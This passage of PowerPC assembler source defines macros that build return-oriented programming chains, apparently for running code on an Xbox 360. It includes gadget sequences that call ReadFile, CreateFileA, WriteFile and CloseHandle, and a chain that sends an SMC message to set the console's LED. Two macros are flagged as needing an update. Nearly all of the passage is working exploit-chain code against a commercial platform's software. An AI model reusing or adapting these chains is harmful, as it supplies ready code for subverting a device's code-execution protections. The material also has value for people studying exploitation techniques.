        # Gadget N: write file size into ReadFile gadget below
        #
        ###########################################################
        WRITE_PTR_TO_GADGET_DATA read_file_scratch, \base_addr, \offset + ((2f + cf_r5_offset) - read_file_base_addr), read_file_size
		
		###########################################################
        # Gadget N: call ReadFile
        #
		#	r3 = file handle (set by previous gadgets)
		#	r4 = buffer to read into (set by previous gadgets)
		#	r5 = size to read (set by previous gadgets)
		#	r6 = &read_file_bytes_read
		#	r7 = NULL
		###########################################################
		CALL_FUNC 2, ReadFile, R3H=0, R3L=0x41414141, R4H=0, R4L=0x41414141, R5H=0, R5L=0x41414141, R6H=0, R6L=read_file_bytes_read, R7H=0, R7L=0
		
		###########################################################
        # Gadget N: call CloseFileHandle
        #
		#	r3 = file handle
		###########################################################
		CALL_FUNC 3, CloseHandle, R3H=0, R3L=0x41414141
        
        ###########################################################
        # Gadget N: epilogue to be implemented by the caller
        #
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################

.endm

###########################################################
# void WRITE_FILE(const char* file_name, void** buffer_ptr, void* base_addr, int offset)
#
#   Reads the contents of file_name and stores it into the address pointed to by buffer_ptr. The buffer
#   must be large enough to hold contents of the entire file. The base_addr
#   pointer is the base address of the ROP chain buffer containing this gadget, and offset is the offset
#   of this gadget from the start of the ROP chain buffer.
#
###########################################################
.macro WRITE_FILE file_name, buffer_ptr, buffer_size, base_addr, offset

    write_file_base_addr = .
	
		.error "WRITE_FILE macro needs to be updated"

        ###########################################################
        # Gadget N: prologue
        #
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################
        .fill   0x50, 1, 0x00
        .long   0x31313131, 0x31313131              # r31
        .long   __restgprlr_31                      # lr
        .long   0x00000000
        
        ###########################################################
        # Gadget N: write the value contained in buffer_ptr to the ReadFile gadget below
        #
        ###########################################################
        WRITE_PTR_TO_GADGET_DATA read_file_scratch, \base_addr, \offset + ((2f + cf_r4_offset) - write_file_base_addr), \buffer_ptr
		
		###########################################################
        # Gadget N: pre-load r3-r7 with argument values, this is required because some xam files (mainly 17559 retail)
		#	will use r7 directly instead of r27 for an initial parameter check. If we don't pre-load r7 the check will
		#	fail and CreateFileA will return an error code.
        #
        ###########################################################
		CALL_FUNC 4, blr_nop, R3H=0, R3L=\file_name, R4H=0, R4L=0x40000000, R5H=0, R5L=0x00000000, R6H=0, R6L=0, R7H=0, R7L=0x00000002
        .fill   0x50, 1, 0x00
        .long   0x31313131, 0x31313131              # r31
        .long   __restgprlr_26                      # lr
        .long   0x00000000
        
        ###########################################################
        # Gadget N: setup for CreateFile call
        #
        #   addi    r1, r1, 0x90
        #   b       __restgprlr_26
        ###########################################################
        .fill   0x58, 1, 0x00
        .long   0x00000000, 0x00000000  # r26 - NULL
        .long   0x00000000, 0x00000002  # r27 - CREATE_ALWAYS
        .long   0x00000000, 0x40000000  # r28 - GENERIC_WRITE
        .long   0x00000000, \file_name  # r29 - file path
        .long   0x30303030, 0x30303030  # r30
        .long   0x00000000, 0x00000080  # r31 - FILE_ATTRIBUTE_NORMAL
        .long   CreateFileA + 0x20      # lr - overshoot CreateFile prologue
        .long   0x00000000
        
        ###########################################################
        # Gadget N: CreateFile
        #
        #   addi      r1, r1, 0xC0
        #   b         __restgprlr_26
        ###########################################################
        .fill   0x88, 1, 0x00
        .long   0x26262626, 0x26262626                  # r26
        .long   0x27272727, 0x27272727                  # r27
        .long   0x28282828, 0x28282828                  # r28
        .long   0x29292929, 0x29292929                  # r29
        .long   0x30303030, 0x30303030                  # r30
        .long   0x00000000, read_file_handle            # r31 - address to store file handle at
        .long   stw_r3                                  # lr
        .long   0x00000000
        
        ###########################################################
        # Gadget N: store file handle
        #
        #   stw     r3, 0(r31)
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################
        
        ###########################################################
        # Gadget N: write file handle into gadgets below
        #
        ###########################################################
        WRITE_PTR_TO_GADGET_DATA read_file_scratch, \base_addr, \offset + ((2f + cf_r3_offset) - write_file_base_addr), read_file_handle
        WRITE_PTR_TO_GADGET_DATA read_file_scratch, \base_addr, \offset + ((3f + cf_r3_offset) - write_file_base_addr), read_file_handle
		
		###########################################################
        # Gadget N: call WriteFile
        #
		#	r3 = file handle (set by previous gadgets)
		#	r4 = buffer to read into (set by previous gadgets)
		#	r5 = size to write
		#	r6 = &read_file_bytes_read
		#	r7 = NULL
		###########################################################
		CALL_FUNC 2, WriteFile, R3H=0, R3L=0x41414141, R4H=0, R4L=0x41414141, R5H=0, R5L=\buffer_size, R6H=0, R6L=read_file_bytes_read, R7H=0, R7L=0
		
		###########################################################
        # Gadget N: call CloseFileHandle
        #
		###########################################################
		CALL_FUNC 3, CloseHandle, R3H=0, R3L=0x41414141
        
        ###########################################################
        # Gadget N: epilogue to be implemented by the caller
        #
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################

.endm

.macro STATUS_TO_LED zero_color, non_zero_color

		.error "STATUS_TO_LED needs to be updated"

		###########################################################
        # Gadget N: prologue
        #
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################
        .fill   0x50, 1, 0x00
        .long   0x00000000, arithmetic_scratch1     # r31
        .long   clamp_not_r3                      	# lr
        .long   0x00000000
		
		###########################################################
        # Gadget N: clamp r3
        #
        #	cmplwi	r3, 0
		#	li		r3, 1
		#	beq		loc_81932E4C
		#		li		r3, 0
		#
		#	addi	r1, r1, 0x60
		#	lwz		r12, -8(r1)
		#	mtlr	r12
		#	blr
        ###########################################################
		.fill 	0x58, 1, 0x00
		.long	stw_r3					# lr
		.long	0x00000000
		
		###########################################################
        # Gadget N: store clamped result to scratch variable
        #
        #	stw		r3, 0(r31)
		#	addi	r1, r1, 0x60
		#	lwz		r12, -0x8(r1)
		#	mtlr	r12
		#	ld		r31, -0x10(r1)
		#	blr
        ###########################################################
		.fill 	0x50, 1, 0x00
		.long	0x31313131, 0x31313131	# r31
		.long	__restgprlr_30			# lr
		.long	0x00000000
		
		###########################################################
        # Gadget N: setup for next gadget
        #
        #	addi	r1, r1, 0x70
		#	lwz		r12, -0x8(r1)
		#	mtlr	r12
		#	ld		r30, -0x18(r1)
		#	ld		r31, -0x10(r1)
		#	blr
        ###########################################################
		.fill 	0x58, 1, 0x00
		.long	0x00000000, \zero_color	<< 8		# r30 - zero color value
		.long	0x00000000, StatusToLedValues		# r31 - location to store led color value
		.long	stw_r30_on_r31						# lr
		.long	0x00000000
		
		###########################################################
        # Gadget N: store r3=0 led value
        #
        #	stw		r30, 0(r31)
		#	addi	r1, r1, 0x70
		#	lwz		r12, -8(r1)
		#	mtlr	r12
		#	ld		r30, -0x18(r1)
		#	ld		r31, -0x10(r1)
		#	blr
        ###########################################################
		.fill 	0x58, 1, 0x00
		.long	0x00000000, \non_zero_color << 8	# r30 - non-zero color value
		.long	0x00000000, StatusToLedValues + 4	# r31 - location to store led color value
		.long	stw_r30_on_r31						# lr
		.long	0x00000000
		
		###########################################################
        # Gadget N: store r3!=0 led value
        #
        #	stw		r30, 0(r31)
		#	addi	r1, r1, 0x70
		#	lwz		r12, -8(r1)
		#	mtlr	r12
		#	ld		r30, -0x18(r1)
		#	ld		r31, -0x10(r1)
		#	blr
        ###########################################################
		.fill 	0x58, 1, 0x00
		.long	0x30303030, 0x30303030										# r30
		.long	0x00000000, StatusToLedValues + mul_r3_4_lwzx_r11__disp		# r31 - address to load from (with displacement for mul_r3_4_lwzx_r11 gadget)
		.long	mr_r31_to_r11												# lr
		.long	0x00000000
		
		###########################################################
        # Gadget N: setup r11 with address to StatusToLedValues
        #
        #	mr		r11, r31
		#	mr		r3, r11
		#	addi	r1, r1, 0x70
		#	lwz		r12, -8(r1)
		#	mtlr	r12
		#	ld		r30, -0x18(r1)
		#	ld		r31, -0x10(r1)
		#	blr
        ###########################################################
		.fill 	0x58, 1, 0x00
		.long	0x30303030, 0x30303030				# r30
		.long	0x00000000, arithmetic_scratch1		# r31 - address to load from
		.long	lwz_r3								# lr
		.long	0x00000000
		
		###########################################################
        # Gadget N: load clamped r3 value
        #
        # 	lwz		r3, 0(r31)
		# 	addi	r1, r1, 0x60
		# 	lwz		r12, var_8(r1)
		# 	mtlr	r12
		# 	ld		r31, var_10(r1)
		# 	blr
        ###########################################################
		.fill 	0x50, 1, 0x00
		.long	0x00000000, mul_r3_4_lwzx_r11		# r31 - function to call
		.long	call_func_dispatch					# lr
		.long	0x00000000
		
		###########################################################
        # Gadget N: load clamped r3 value
        #
        #	mtctr	r31
		#	bctrl
		#	addi	r1, r1, 0x60
		#	lwz		r12, -8(r1)
		#	mtlr	r12
		#	ld		r31, -0x10(r1)
		#	blr
        ###########################################################
		.fill 	0x50, 1, 0x00
		.long	0x31313131, 0x31313131		# r31
		.long	__restgprlr_30				# lr
		.long	0x00000000
		
		###########################################################
        # Gadget N: load color value
        #
        #	slwi	r10, r3, 2
		#	addi	r11, r11, 0x3D64
		#	lwzx	r3, r10, r11
		#	blr
        ###########################################################
		
		###########################################################
        # Gadget N: setup for OR operation
        #
        #	addi	r1, r1, 0x70
		#	lwz		r12, -0x8(r1)
		#	mtlr	r12
		#	ld		r30, -0x18(r1)
		#	ld		r31, -0x10(r1)
		#	blr
        ###########################################################
		.fill 	0x58, 1, 0x00
		.long   0x00000000, 0x99FF0000     			# r30 - color command value
        .long   0x31313131, 0x31313131				# r31
        .long   0x818CB880                      	# lr
        .long   0x00000000
		
		###########################################################
        # Gadget N: OR the SMC led command with the color value chosen
        #
        #	or		r3, r3, r30
		#	addi	r1, r1, 0x70
		#	lwz		r12, -8(r1)
		#	mtlr	r12
		#	ld		r30, -0x18(r1)
		#	ld		r31, -0x10(r1)
		#	blr
        ###########################################################
		.fill 	0x58, 1, 0x00
		.long	0x30303030, 0x30303030				# r30
		.long   0x00000000, smc_command_buffer      # r31 - address of command buffer
		.long   stw_r3                      		# lr
        .long   0x00000000
        
        ###########################################################
        # Gadget N: write led color override command to smc command buffer
        #
        #	stw		r3, 0(r31)
		#	addi	r1, r1, 0x60
		#	lwz		r12, -0x8(r1)
		#	mtlr	r12
		#	ld		r31, -0x10(r1)
		#	blr
        ###########################################################
		
		###########################################################
        # Gadget N: call HalSendSMCMessage
        #
		#	r3 = command buffer address
		#	r4 = response = false
		###########################################################
		CALL_FUNC 111, HalSendSMCMessage, R3H=0, R3L=smc_command_buffer, R4H=0, R4L=0
		
		###########################################################
        # Gadget N: epilogue to be implemented by the caller
        #
        #   addi    r1, r1, 0x60
        #   lwz     r12, -0x8(r1)
        #   mtlr    r12
        #   ld      r31, -0x10(r1)
        #   blr
        ###########################################################

.endm



